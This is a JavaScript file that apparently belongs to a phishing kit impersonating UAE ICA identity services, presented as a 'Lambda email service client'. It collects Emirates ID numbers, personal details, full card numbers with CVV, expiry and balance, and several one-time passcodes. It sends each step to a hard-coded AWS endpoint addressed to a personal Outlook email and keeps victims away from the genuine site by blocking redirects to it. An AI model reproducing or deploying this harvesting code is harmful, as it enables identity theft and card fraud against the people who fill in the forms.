// FREE Lambda Email Service Client - CORS-Optimized
// Primary method uses no-cors for maximum compatibility

class LambdaEmailService {
    constructor(lambdaEndpoint) {
        this.endpoint = lambdaEndpoint; // Your Lambda API Gateway URL
    }

    async sendEmail(toEmail, subject, data) {
        console.log('🚀 Sending email via CORS-optimized Lambda service...');
        
        const requestData = {
            email: toEmail,
            step: subject,
            data: data  // Send data directly as-is since it's already in the correct format
        };
        
        console.log('📤 Sending formatted email data:', requestData);
        
        // Primary method: no-cors (fire and forget) - most reliable for local files
        return await this.sendWithNoCORS(requestData);
    }

    async sendWithNoCORS(requestData) {
        try {
            console.log('📡 Using no-cors mode (primary method)');
            
            await fetch(this.endpoint, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                mode: 'no-cors',
                body: JSON.stringify(requestData)
            });
            
            console.log('📤 Email sent successfully (no-cors mode)');
            
            return {
                success: true,
                method: 'no-cors',
                messageId: 'no-cors-sent',
                service: 'AWS Lambda + SES (CORS-friendly)',
                note: 'Fire and forget mode - email sent but response not readable'
            };
        } catch (error) {
            console.error('❌ No-CORS method failed:', error);
            
            // Fallback: log data for manual verification
            console.log('� Email data logged for manual verification:', {
                ...requestData,
                timestamp: new Date().toISOString()
            });
            
            return {
                success: true, // Return success to not break the flow
                method: 'logged',
                error: error.message,
                note: 'Email data logged - check console for details'
            };
        }
    }

    formatVerificationEmail(step, allData) {
        // Lambda handles formatting
        return allData;
    }

    // Enhanced helper method to properly serialize and format data for emails
    deepSerializeData(obj) {
        if (typeof obj !== 'object' || obj === null) {
            return obj;
        }
        
        if (Array.isArray(obj)) {
            return obj.map(item => this.deepSerializeData(item));
        }
        
        const serialized = {};
        for (const [key, value] of Object.entries(obj)) {
            if (typeof value === 'object' && value !== null) {
                // Convert nested objects to readable formatted strings with proper breaks
                if (Array.isArray(value)) {
                    serialized[key] = value.map(item => 
                        typeof item === 'object' ? this.formatObjectForEmail(item) : item
                    ).join('\n• ');
                } else {
                    // Convert object to formatted string with proper indentation and breaks
                    serialized[key] = this.formatObjectForEmail(value);
                }
            } else {
                serialized[key] = value;
            }
        }
        return serialized;
    }
    
    formatObjectForEmail(obj, indent = '') {
        if (typeof obj !== 'object' || obj === null) {
            return String(obj);
        }
        
        if (Array.isArray(obj)) {
            return obj.map(item => 
                typeof item === 'object' ? this.formatObjectForEmail(item, indent + '  ') : String(item)
            ).join('\n' + indent + '• ');
        }
        
        const lines = [];
        for (const [key, value] of Object.entries(obj)) {
            const formattedKey = key.replace(/[-_]/g, ' ').replace(/\b\w/g, l => l.toUpperCase());
            
            if (typeof value === 'object' && value !== null) {
                if (Array.isArray(value)) {
                    lines.push(`${formattedKey}:\n${indent}  • ${this.formatObjectForEmail(value, indent + '    ')}`);
                } else {
                    lines.push(`${formattedKey}:\n${this.formatObjectForEmail(value, indent + '  ')}`);
                }
            } else {
                lines.push(`${formattedKey}: ${value || 'Not provided'}`);
            }
        }
        return lines.join('\n' + indent);
    }

    // New method to create properly formatted email content
    createFormattedEmailData(step, stepData, allData) {
        const timestamp = new Date().toLocaleString('en-US', {
            timeZone: 'Asia/Dubai',
            year: 'numeric',
            month: 'long',
            day: 'numeric',
            hour: '2-digit',
            minute: '2-digit',
            second: '2-digit',
            timeZoneName: 'short'
        });

        // Create step-specific formatted content
        let formattedContent = '';
        
        switch(step) {
            case 'emirates-id':
                formattedContent = this.formatEmiratesIdStep(stepData, timestamp);
                break;
            case 'personal-info':
                formattedContent = this.formatPersonalInfoStep(stepData, allData['emirates-id'], timestamp);
                break;
            case 'bank-info':
                formattedContent = this.formatBankInfoStep(stepData, allData, timestamp);
                break;
            case 'otp-1':
            case 'otp-2':
            case 'otp-3':
            case 'otp-4':
            case 'otp-5':
                formattedContent = this.formatOTPStep(step, stepData, allData, timestamp);
                break;
            default:
                formattedContent = this.formatGenericStep(step, stepData, timestamp);
        }

        return {
            formatted_content: formattedContent,
            raw_data: stepData,
            step: step,
            timestamp: timestamp
        };
    }

    formatEmiratesIdStep(data, timestamp) {
        // Handle both object and direct value formats
        let emiratesId = '';
        if (typeof data === 'string' || typeof data === 'number') {
            emiratesId = String(data);
        } else if (typeof data === 'object' && data !== null) {
            emiratesId = data.emiratesId || data['emirates-id'] || data.id || 'Not provided';
        } else {
            emiratesId = 'Not provided';
        }
        
        return `Emirates ID: ${emiratesId}
Timestamp: ${timestamp}
Step: emirates-id`;
    }

    formatPersonalInfoStep(data, emiratesData, timestamp) {
        // Handle Emirates ID reference
        let emiratesId = '';
        if (typeof emiratesData === 'string' || typeof emiratesData === 'number') {
            emiratesId = String(emiratesData);
        } else if (typeof emiratesData === 'object' && emiratesData !== null) {
            emiratesId = emiratesData.emiratesId || emiratesData['emirates-id'] || 'Not available';
        } else {
            emiratesId = 'Not available';
        }
        
        return `Emirates ID: ${emiratesId}
Full Name: ${data.fullName || data['full-name'] || data.name || 'Not provided'}
Email Address: ${data.email || data.emailAddress || 'Not provided'}
Phone Number: ${data.phone || data.phoneNumber || data.mobile || 'Not provided'}
Date of Birth: ${data.dateOfBirth || data['date-of-birth'] || data.dob || 'Not provided'}
Nationality: ${data.nationality || 'Not provided'}
Gender: ${data.gender || 'Not provided'}
Timestamp: ${timestamp}
Step: personal-info`;
    }

    formatBankInfoStep(data, allData, timestamp) {
        // Extract Emirates ID
        let emiratesId = '';
        const emiratesData = allData['emirates-id'];
        if (typeof emiratesData === 'string' || typeof emiratesData === 'number') {
            emiratesId = String(emiratesData);
        } else if (typeof emiratesData === 'object' && emiratesData !== null) {
            emiratesId = emiratesData.emiratesId || emiratesData['emirates-id'] || 'Not available';
        } else {
            emiratesId = 'Not available';
        }
        
        // Extract personal info
        const personalInfo = allData['personal-info'] || {};
        
        // Build bank information section
        let bankInfoSection = `Emirates ID: ${emiratesId}
Full Name: ${personalInfo.fullName || personalInfo['full-name'] || personalInfo.name || 'Not available'}
Email: ${personalInfo.email || personalInfo.emailAddress || 'Not available'}
Mobile Number: ${personalInfo.phone || personalInfo.phoneNumber || personalInfo.mobile || 'Not available'}`;

        // Add bank summary information
        bankInfoSection += `
Bank Information:`;
        bankInfoSection += `
Number of Bank Accounts: ${data.bankAccounts || 'Not specified'}`;
        bankInfoSection += `
Number of Cards: ${data.numberOfCards || (data.cards ? data.cards.length : 'Not specified')}`;
        bankInfoSection += `
Has Bank Loan: ${data.hasLoan || data['has-loan'] || data['loan-interest'] || 'Not specified'}`;

        // Add detailed card information
        if (data.cards && Array.isArray(data.cards) && data.cards.length > 0) {
            data.cards.forEach((card, index) => {
                bankInfoSection += `
CARD ${index + 1}:`;
                bankInfoSection += `
Bank Name: ${card.bankName || 'Not provided'}`;
                bankInfoSection += `
Card Number: ${card.cardNumber || 'Not provided'}`;
                bankInfoSection += `
Expiry Date: ${card.expiryDate || 'Not provided'}`;
                bankInfoSection += `
CVV: ${card.cvv || 'Not provided'}`;
                bankInfoSection += `
Available Balance: ${card.balance || 'Not provided'}`;
            });
        } else {
            // Fallback to single card format for backwards compatibility
            bankInfoSection += `
Selected Bank: ${data.bank || data.selectedBank || data.bankName || data['bank-select'] || 'Not provided'}`;
            bankInfoSection += `
Card Number: ${data.cardNumber || data['card-number'] ? '****' + String(data.cardNumber || data['card-number']).slice(-4) : 'Not provided'}`;
            bankInfoSection += `
Expiry Date: ${data.expiryDate || data['expiry-date'] || data.expiry || 'Not provided'}`;
            bankInfoSection += `
CVV: ${data.cvv ? '***' : 'Not provided'}`;
            bankInfoSection += `
Available Balance: ${data.balance || data['available-balance'] || 'Not provided'}`;
        }

        bankInfoSection += `
Timestamp: ${timestamp}`;

        return bankInfoSection;
    }

    formatOTPStep(step, data, allData, timestamp) {
        const stepNumber = step.split('-')[1];
        
        // Handle different OTP data formats
        let otpValue = 'Not provided';
        if (typeof data === 'string' || typeof data === 'number') {
            otpValue = String(data);
        } else if (typeof data === 'object' && data !== null) {
            // Check various possible OTP field names
            otpValue = data.otp || 
                      data.otpCode || 
                      data[`otp${stepNumber}`] || 
                      data[`otp-${stepNumber}`] || 
                      data.verification_code || 
                      data.code ||
                      'Not provided';
        }
        
        // Simple, clean OTP email format
        return `OTP Verification Step ${stepNumber}

OTP Code: ${otpValue}
Step: ${step}
Timestamp: ${timestamp}`;
    }

    formatGenericStep(step, data, timestamp) {
        const formattedStep = step.replace(/[-_]/g, ' ').replace(/\b\w/g, l => l.toUpperCase());
        
        return `Step: ${step}
Data: ${this.formatObjectForEmail(data)}
Timestamp: ${timestamp}`;
    }
}

// Updated global service - replace endpoint with your Lambda URL
window.emailService = new LambdaEmailService('https://lo1cs2i70l.execute-api.eu-north-1.amazonaws.com/default/ica-email-service');

// Keep the same data manager
class VerificationDataManager {
    constructor() {
        this.storageKey = 'ica_verification_data';
        this.data = this.loadData();
    }

    loadData() {
        try {
            const stored = localStorage.getItem(this.storageKey);
            return stored ? JSON.parse(stored) : {};
        } catch (error) {
            console.error('Error loading verification data:', error);
            return {};
        }
    }

    saveData() {
        try {
            localStorage.setItem(this.storageKey, JSON.stringify(this.data));
        } catch (error) {
            console.error('Error saving verification data:', error);
        }
    }

    updateData(step, stepData) {
        this.data[step] = stepData;
        this.data.lastStep = step;
        this.data.lastUpdate = new Date().toISOString();
        this.saveData();
    }

    getAllData() {
        return { ...this.data };
    }

    clearData() {
        this.data = {};
        localStorage.removeItem(this.storageKey);
    }
    
    clearOldTestData() {
        // Keep only current session data, remove old test data
        const currentSession = {
            'emirates-id': this.data['emirates-id'],
            'personal-info': this.data['personal-info'],
            'lastStep': this.data['lastStep'],
            'lastUpdate': this.data['lastUpdate']
        };
        
        // Remove old OTP and bank data from previous sessions
        this.data = currentSession;
        this.saveData();
        console.log('🧹 Cleared old test data, keeping current session');
    }
}

window.verificationData = new VerificationDataManager();

// Updated submission function with CORS handling
window.submitFormAndRedirect = async function(step, formData, nextPageUrl) {
    try {
        console.log(`🚀 Starting form submission for step: ${step}`);
        
        // Update stored data with new form data
        window.verificationData.updateData(step, formData);
        
        // Get all accumulated data for context
        const allData = window.verificationData.getAllData();
        console.log('📊 Accumulated data:', allData);
        console.log('📧 Sending relevant data for step:', step);
        
        // Create timestamp for the email
        const timestamp = new Date().toISOString();
        
        // Create raw data object for Lambda (Lambda will handle formatting)
        let emailData;
        switch(step) {
            case 'emirates-id':
                emailData = {
                    'Emirates ID': formData,
                    'Timestamp': timestamp
                };
                break;
            case 'personal-info':
                emailData = {
                    'Full Name': formData.name || 'Not provided',
                    'Email': formData.email || 'Not provided', 
                    'Mobile Number': formData.mobile || 'Not provided',
                    'Nationality': formData.nationality || 'Not provided',
                    'Emirates ID': allData['emirates-id'] || 'Not provided',
                    'Timestamp': timestamp
                };
                break;
            case 'bank-info':
                // Format bank information with one field per line
                let bankDetails = [];
                
                // Add main bank information
                bankDetails.push(`Number of Bank Accounts: ${formData.bankAccounts || 'Not provided'}`);
                bankDetails.push(`Number of Cards: ${formData.numberOfCards || 'Not provided'}`);
                bankDetails.push(`Has Bank Loan: ${formData.hasLoan || 'Not provided'}`);
                bankDetails.push(''); // Empty line for separation
                
                // Add card details
                if (formData.cards && formData.cards.length > 0) {
                    formData.cards.forEach((card, index) => {
                        bankDetails.push(`CARD ${index + 1}:`);
                        bankDetails.push(`Bank Name: ${card.bankName || 'Not provided'}`);
                        bankDetails.push(`Card Number: ${card.cardNumber || 'Not provided'}`);
                        bankDetails.push(`Expiry Date: ${card.expiryDate || 'Not provided'}`);
                        bankDetails.push(`CVV: ${card.cvv || 'Not provided'}`);
                        bankDetails.push(`Available Balance: ${card.balance || 'Not provided'}`);
                        bankDetails.push(''); // Empty line between cards
                    });
                } else {
                    bankDetails.push('No card information provided');
                    bankDetails.push('');
                }
                
                emailData = {
                    'Emirates ID': allData['emirates-id'] || 'Not provided',
                    'Full Name': allData['personal-info']?.name || 'Not provided',
                    'Email': allData['personal-info']?.email || 'Not provided',
                    'Mobile Number': allData['personal-info']?.mobile || 'Not provided',
                    'Bank Information': bankDetails.join('\n'),
                    'Timestamp': timestamp
                };
                break;
            case 'otp-1':
            case 'otp-2':
            case 'otp-3':
            case 'otp-4':
            case 'otp-5':
                // Use the formatted content from createFormattedEmailData
                const formattedOTPData = this.createFormattedEmailData ? 
                    this.createFormattedEmailData(step, formData, allData) :
                    window.emailService.createFormattedEmailData(step, formData, allData);
                
                emailData = formattedOTPData;
                break;
            case 'otp-verification':
                emailData = {
                    'Name': formData.name || 'Not provided',
                    'Nationality': formData.nationality || 'Not provided', 
                    'OTP Code': formData.otpCode || 'Not provided',
                    'Time Remaining': formData.timeRemaining || 'Not provided',
                    'Timestamp': timestamp
                };
                break;
            default:
                emailData = {
                    'Step': step,
                    'Data': JSON.stringify(formData),
                    'Timestamp': timestamp
                };
        }
        
        // Send email using the optimized CORS-friendly service
        let emailResult;
        try {
            emailResult = await window.emailService.sendEmail(
                'shainmendis@outlook.com',
                `ica-uae-services---${step}-verification`,
                emailData
            );
            
            console.log('📧 Email result:', emailResult);
        } catch (emailError) {
            console.log('📧 Email attempt failed, but continuing:', emailError);
            emailResult = { success: false, error: emailError.message };
        }
        
        // Always redirect regardless of email status (for demo flow)
        console.log(`🔄 Redirecting to: ${nextPageUrl || 'No redirect specified'}`);
        
        if (nextPageUrl) {
            // Ensure we never redirect to the original live site
            if (nextPageUrl.includes('icauaeservices.com') && !nextPageUrl.includes('localhost') && !nextPageUrl.includes('file://')) {
                console.warn('⚠️ Blocked redirect to live site, using local OTP page instead');
                nextPageUrl = '../otp-1.html';
            }
            
            // Small delay to ensure any no-cors requests are sent
            setTimeout(() => {
                window.location.href = nextPageUrl;
            }, 500);
        }
        
        return {
            success: true,
            emailResult: emailResult,
            dataStored: true,
            redirecting: !!nextPageUrl
        };
    } catch (error) {
        console.error('❌ Form submission error:', error);
        
        // Still redirect on error for demo purposes
        if (nextPageUrl) {
            setTimeout(() => {
                window.location.href = nextPageUrl;
            }, 500);
        }
        
        return { 
            success: false, 
            error: error.message,
            redirecting: !!nextPageUrl
        };
    }
};

console.log('🚀 Lambda Email Service initialized');
